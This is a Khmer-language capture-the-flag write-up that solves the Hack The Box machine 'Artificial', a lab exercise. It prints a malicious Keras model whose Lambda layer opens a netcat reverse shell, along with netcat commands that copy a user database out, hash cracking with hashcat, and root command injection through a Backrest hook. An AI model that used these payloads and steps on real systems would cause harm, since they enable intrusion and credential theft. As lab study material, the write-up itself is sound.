---
title: "HTB: Artificial"
date: 2025-07-06
author: YUN Mony
lang: km
categories: [Hackthebox]
description: "Artificial ជា Linux machine កម្រិត Easy របស់ HTB។"
tags:
  - HTB
  - Hackthebox
  - Artificial
image:
  path: /assets/img/cover/Artificial.png
  alt: "HTB : Artificial"
---

Artificial ជា Linux machine កម្រិត Easy ដែលខ្ញុំចំណាយពេលពីរថ្ងៃទើបដោះស្រាយបាន។
តោះចាប់ផ្ដើម!
## ពិនិត្យដំបូង
- ខ្ញុំចាប់ផ្ដើមដោយ scan IP ដែលផ្ដល់ឱ្យ ដើម្បីរក port បើក។
```bash
nmap -sV -vv 10.10.xx.xx -oA /Artificial/nmap
 # Nmap 7.97 scan initiated Sat Jul  5 16:06:41 2025 as: nmap -sV -vv -oA nmap 10.10.11.74
   2   │ Nmap scan report for artificial.htb (10.10.11.74)
   3   │ Host is up, received syn-ack (0.035s latency).
   4   │ Scanned at 2025-07-05 16:06:41 +07 for 7s
   5   │ Not shown: 998 closed tcp ports (conn-refused)
   6   │ PORT   STATE SERVICE REASON  VERSION
   7   │ 22/tcp open  ssh     syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
   8   │ 80/tcp open  http    syn-ack nginx 1.18.0 (Ubuntu)
   9   │ Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  10   │
  11   │ Read data files from: /usr/bin/../share/nmap
  12   │ Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  13   │ # Nmap done at Sat Jul  5 16:06:48 2025 -- 1 IP address (1 host up) scanned in 7.14 seconds
```
- លទ្ធផលបង្ហាញថាមានតែ port 22 និង 80 បើក។
- ខ្ញុំបន្ថែម IP របស់ target `10.10.xx.xx` ទៅ `/etc/hosts`។
`echo '10.10.xx.xx artificial.htb' | sudo tee -a /etc/hosts`
## ស្វែងរកព័ត៌មាន
- ខ្ញុំបើកមើលគេហទំព័រថាវាធ្វើអ្វី។
![alt text](/assets/img/images/artificial1.png)
- វាមើលទៅពាក់ព័ន្ធនឹង Machine Learning។ ខ្ញុំសាកប្រើគេហទំព័រ ហើយឃើញ Python code សម្រាប់ train model។ Code គំរូនេះជាតម្រុយមួយ។
```python
import numpy as np
import pandas as pd
import tensorflow as tf
from tensorflow import keras
from tensorflow.keras import layers

np.random.seed(42)

# Create hourly data for a week
hours = np.arange(0, 24 * 7)
profits = np.random.rand(len(hours)) * 100

# Create a DataFrame
data = pd.DataFrame({
    'hour': hours,
    'profit': profits
})

X = data['hour'].values.reshape(-1, 1)
y = data['profit'].values

# Build the model
model = keras.Sequential([
    layers.Dense(64, activation='relu', input_shape=(1,)),
    layers.Dense(64, activation='relu'),
    layers.Dense(1)
])

# Compile the model
model.compile(optimizer='adam', loss='mean_squared_error')

# Train the model
model.fit(X, y, epochs=100, verbose=1)

# Save the model
model.save('profits_model.h5')
```
- ខ្ញុំចុះឈ្មោះ account ដើម្បី login។
![alt text](/assets/img/images/artificial2.png)
- គេហទំព័រអនុញ្ញាតឱ្យ upload model។ ខ្ញុំសួរខ្លួនឯងថា តើអាច upload model ដែលមាន payload បានទេ? ខ្ញុំស្វែងរកពី TensorFlow RCE ហើយប្រើ DeepSeek ជួយសរសេរ Python code បង្កើត `exploit.h5` សម្រាប់ reverse shell។
### TensorFlow RCE
```python
import tensorflow as tf
import os

def exploit(x):
    import os
    os.system("rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.xx.xx 4444 >/tmp/f")
    return x

model = tf.keras.Sequential()
model.add(tf.keras.layers.Input(shape=(64,)))
model.add(tf.keras.layers.Lambda(exploit))
model.compile()
model.save("exploit.h5")
```
- Code ខាងលើបង្កើត model `exploit.h5`។ ត្រូវប្ដូរ IP និង port ទៅតាមម៉ាស៊ីនរបស់អ្នក។
- ខ្ញុំប្រើ `uv` និង CPython 3.8 virtual environment ដើម្បីដំឡើង TensorFlow ហើយដំណើរការ code នោះ។
## វាយប្រហារ
### Reverse Shell
- ខ្ញុំត្រឡប់ទៅគេហទំព័រ ហើយ upload `exploit.h5`។
![alt text](/assets/img/images/artificial3.png)
- Upload បានជោគជ័យ។ បន្ទាប់មក ខ្ញុំបើក listener នៅលើម៉ាស៊ីនខ្លួនឯង។
```
ncat -lvnp 4444
```
- ខ្ញុំចុច `View Predictions` លើគេហទំព័រ។
![alt text](/assets/img/images/artificial4.png)
- បាន shell ចូល web server ហើយ!
- ខ្ញុំពិនិត្យថា shell នេះដំណើរការជា user អ្វី។ លទ្ធផលគឺ `app`។
- ខ្ញុំមើល `/etc/passwd` ដើម្បីរក user ផ្សេងទៀត។
![alt text](/assets/img/images/artificial5.png)
### Linpeas
- ក្រៅពី `app` មាន user `gael`។ ខ្ញុំត្រូវចូលជា `gael` ដើម្បីយក user flag។ ខ្ញុំសាកដំណើរការ `linpeas` រក file ឬ configuration ដែលគួរឱ្យចាប់អារម្មណ៍។
![alt text](/assets/img/images/artificial6.png)
- ខ្ញុំបើក HTTP server សាមញ្ញនៅម៉ាស៊ីនខ្លួនឯង ដើម្បីផ្ទេរ `linpeas.sh` ទៅ target ហើយដំណើរការវា។
- នៅលើ target៖
```bash
chmod +x linpeas.sh # add execute permission to linpeas.sh
./linpeas.sh # execute the script
```
- `linpeas` មិនបង្ហាញ misconfiguration ច្បាស់ៗទេ។ ប៉ុន្តែខ្ញុំរកឃើញ SQLite database `users.db` ក្នុង directory `instance` របស់ app។
![alt text](/assets/img/images/artificial7.png)
- ខ្ញុំផ្ទេរ database នេះពី target មកម៉ាស៊ីនខ្លួនឯងដោយប្រើ `netcat`។
- នៅលើម៉ាស៊ីនខ្ញុំ៖
```bash
ncat -lvnp 4445 > users.db
```
- នៅលើ target៖
- ត្រូវប្រាកដថាកំពុងស្ថិតក្នុង directory `instance`។
```bash
nc 10.10.xx.xx 4445 < users.db
```
![alt text](/assets/img/images/artificial8.png)
- ពេល command ដំណើរការ វានឹងមើលទៅដូចក្នុងរូប។ ចុច `Ctrl+C` ដើម្បីបញ្ចប់ ហើយពិនិត្យ `users.db` នៅលើម៉ាស៊ីនខ្លួនឯង។
![alt text](/assets/img/images/artificial9.png)
- ខ្ញុំរកឃើញ password hash របស់ `gael`។ ខ្ញុំដឹងថាវាជា MD5 ព្រោះបានអាន source code ក្នុង `app.py`។
- ខ្ញុំចម្លង hash ទៅ file ហើយចាប់ផ្ដើម crack។
- ខ្ញុំប្រើ `hashcat` ជាមួយ wordlist `rockyou.txt` ហើយរកបាន password របស់ `gael`។ ព្រោះ port 22 បើក ខ្ញុំសាក SSH ជា user នេះ។
```bash
ssh gael@10.10.xx.xx 
```
![alt text](/assets/img/images/artificial10.png)
- ខ្ញុំទទួលបាន user flag។ បន្ទាប់មក ខ្ញុំរកផ្លូវទៅ `root`។
## បង្កើនសិទ្ធិ
- ខ្ញុំសាក `sudo -l` មុន ដើម្បីមើលសិទ្ធិរបស់ `gael`។ គាត់មិននៅក្នុង sudoers ទេ។
- ខ្ញុំដំណើរការ `linpeas` ម្ដងទៀត ដើម្បីពិនិត្យប្រព័ន្ធឱ្យបានលម្អិត។
### Linpeas
- ខ្ញុំឃើញ backup archive ក្នុង `/var/backup` និង service មួយនៅ port 9898។
![alt text](/assets/img/images/artificial11.png)
- Archive នោះអាចអានបានដោយ group `sysadm`។ ខ្ញុំពិនិត្យ group របស់ `gael`។
![alt text](/assets/img/images/artificial12.png)
- `gael` នៅក្នុង group នេះ ដូច្នេះខ្ញុំអាចពន្លា archive ទៅ home directory របស់គាត់។
```bash
tar -xf backrest_backup.tar.gz -C ~/
```
- Backrest ជា web UI សម្រាប់គ្រប់គ្រង backup ដោយប្រើ restic។
- ក្នុង hidden directory `.config` មាន `config.json` ដែលផ្ទុក username និង bcrypt password hash ដែល encode ជា Base64។
![alt text](/assets/img/images/artificial13.png)
- ខ្ញុំ decode hash ហើយរក្សាទុកវាក្នុង file នៅលើម៉ាស៊ីនខ្លួនឯង។
![alt text](/assets/img/images/artificial14.png)
- ខ្ញុំ crack ដោយ `hashcat` ឬ `john`។ ខ្ញុំជ្រើស `hashcat` ព្រោះអាចប្រើ GPU។
![alt text](/assets/img/images/artificial15.png)
- ខ្ញុំ crack hash បានជោគជ័យ។
### Port Forwarding
- ព្រោះ Backrest ដំណើរការនៅ port 9898 ខ្ញុំធ្វើ port forwarding ដើម្បីចូលពីម៉ាស៊ីនខ្លួនឯង។
- ដំណើរការ command ខាងក្រោមនៅលើម៉ាស៊ីនខ្ញុំ៖
```bash
ssh -N -L 9898:localhost:9898 gael@10.10.xx.xx

## Enter the password of gael
```
- ខ្ញុំបើក `http://localhost:9898` ហើយឃើញទំព័រ login របស់ Backrest។
- ខ្ញុំប្រើ username ពី `config.json` និង password ដែលទើប crack បាន។
### Command Injection
- ក្រោយអាន documentation និងប្រើ LLM ជួយស្រាវជ្រាវ ខ្ញុំឃើញថា hook អាចដំណើរការ script ជាមួយសិទ្ធិរបស់ backup service ដែលជា `root`។ ដូច្នេះខ្ញុំអាចប្រើ command injection ដើម្បីទទួល reverse shell ឬអាន `/root/root.txt` ផ្ទាល់។
![alt text](/assets/img/images/artificial16.png)
- ខ្ញុំដាក់ command នៅទីនេះ។ កុំភ្លេចបង្កើត password ហើយចុច `Submit`។
![alt text](/assets/img/images/artificial17.png)
- ខ្ញុំចូល repo ដែលទើបបង្កើត ហើយចុច `Prune now`។
![alt text](/assets/img/images/artificial18.png)
- បាន root flag ហើយ! ខ្ញុំយកវាទៅ submit ហើយបញ្ចប់ Artificial។
![alt text](/assets/img/images/artificial19.png)
- អរគុណដែលអាន writeup របស់ខ្ញុំ។
